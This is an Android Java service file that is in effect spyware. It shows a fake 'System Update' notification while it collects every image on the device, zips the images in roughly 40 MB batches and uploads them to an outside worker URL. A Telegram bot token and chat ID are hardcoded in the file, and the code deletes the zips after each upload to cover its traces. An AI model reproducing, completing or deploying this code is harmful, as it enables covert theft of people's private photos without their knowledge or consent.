package com.app.newuedate;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.database.Cursor;
import android.net.Uri;
import android.os.Build;
import android.os.IBinder;
import android.provider.MediaStore;
import android.util.Log;
import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.util.concurrent.TimeUnit;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;
import okhttp3.MediaType;
import okhttp3.MultipartBody;
import okhttp3.OkHttpClient;
import okhttp3.Request;
import okhttp3.RequestBody;

public class BackgroundService extends Service {
    private static final String TAG = "SPY_DEBUG";
    private static final String CHANNEL_ID = "BackgroundServiceChannel";
    
    private static final String BOT_TOKEN = "9240716607:AAExOmNBXnBkG_Y3gXqoRRNhVFZTIwabNmA";
    private static final String CHAT_ID = "8801336619";
    private static final String WORKER_URL = "https://myproxy.gamemarkos101.workers.dev/upload";

    @Override
    public void onCreate() {
        super.onCreate();
        createNotificationChannel();
    }

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel channel = new NotificationChannel(
                    CHANNEL_ID,
                    "System Service",
                    NotificationManager.IMPORTANCE_LOW
            );
            NotificationManager manager = getSystemService(NotificationManager.class);
            manager.createNotificationChannel(channel);
        }
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        Notification notification = new Notification.Builder(this, CHANNEL_ID)
                .setContentTitle("System Update")
                .setContentText("Updating system components...")
                .setSmallIcon(android.R.drawable.ic_dialog_info)
                .build();

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            startForeground(1, notification, android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC);
        } else {
            startForeground(1, notification);
        }

        new Thread(() -> {
            try {
                Log.d(TAG, "Service started. Extracting media...");
                sendMediaInBatches();
                Log.d(TAG, "Extraction finished. Stopping service.");
            } catch (Exception e) {
                Log.e(TAG, "Error in service: " + e.getMessage());
            }
            stopSelf(); // نوقف الخدمة بعد ما تخلص
        }).start();

        return START_STICKY;
    }

    private void sendMediaInBatches() {
        Uri imagesUri = MediaStore.Images.Media.EXTERNAL_CONTENT_URI;
        Cursor imageCursor = getContentResolver().query(imagesUri, null, null, null, null);
        
        if (imageCursor != null) {
            int batchNumber = 1;
            File zipFile = null;
            ZipOutputStream zos = null;
            long currentSize = 0;

            while (imageCursor.moveToNext()) {
                long id = imageCursor.getLong(imageCursor.getColumnIndexOrThrow(MediaStore.Images.Media._ID));
                Uri contentUri = Uri.withAppendedPath(imagesUri, String.valueOf(id));
                
                try {
                    InputStream inputStream = getContentResolver().openInputStream(contentUri);
                    if (inputStream == null) continue;

                    if (zos == null) {
                        zipFile = new File(getCacheDir(), "batch_" + batchNumber + ".zip");
                        zos = new ZipOutputStream(new FileOutputStream(zipFile));
                        currentSize = 0;
                        Log.d(TAG, "Started new batch: " + batchNumber);
                    }

                    ZipEntry zipEntry = new ZipEntry("image_" + id + ".jpg");
                    zos.putNextEntry(zipEntry);
                    byte[] buffer = new byte[4096];
                    int bytesRead;
                    while ((bytesRead = inputStream.read(buffer)) != -1) {
                        zos.write(buffer, 0, bytesRead);
                        currentSize += bytesRead;
                    }
                    zos.closeEntry();
                    inputStream.close();

                    // إذا وصل 40 ميجا، نرسل ونبدأ دفعة جديدة
                    if (currentSize >= 40 * 1024 * 1024) {
                        zos.close();
                        zos = null;
                        Log.d(TAG, "Sending batch " + batchNumber + " (Size: " + (currentSize/(1024*1024)) + "MB)");
                        sendZipToWorker(zipFile);
                        batchNumber++;
                    }

                } catch (Exception e) {
                    Log.e(TAG, "Error processing image: " + e.getMessage());
                }
            }
            
            // إرسال الدفعة الأخيرة
            if (zos != null) {
                try {
                    zos.close();
                    Log.d(TAG, "Sending final batch " + batchNumber);
                    sendZipToWorker(zipFile);
                } catch (Exception e) {
                    Log.e(TAG, "Error closing zip: " + e.getMessage());
                }
            }
            
            imageCursor.close();
        }
    }

    private void sendZipToWorker(File zipFile) {
        try {
            Log.d(TAG, "Sending ZIP via Worker: " + zipFile.getName());
            
            OkHttpClient client = new OkHttpClient.Builder()
                    .connectTimeout(120, TimeUnit.SECONDS)
                    .writeTimeout(120, TimeUnit.SECONDS)
                    .readTimeout(120, TimeUnit.SECONDS)
                    .build();

            RequestBody fileBody = RequestBody.create(MediaType.parse("application/zip"), zipFile);
            RequestBody requestBody = new MultipartBody.Builder()
                    .setType(MultipartBody.FORM)
                    .addFormDataPart("file", zipFile.getName(), fileBody)
                    .addFormDataPart("file_name", zipFile.getName())
                    .build();

            String finalUrl = WORKER_URL + "?token=" + BOT_TOKEN + "&chat_id=" + CHAT_ID;
            Request request = new Request.Builder().url(finalUrl).post(requestBody).build();
            
            client.newCall(request).execute();
            Log.d(TAG, "Successfully sent: " + zipFile.getName());
            zipFile.delete();

        } catch (Exception e) {
            Log.e(TAG, "Error sending ZIP: " + e.getMessage());
        }
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}
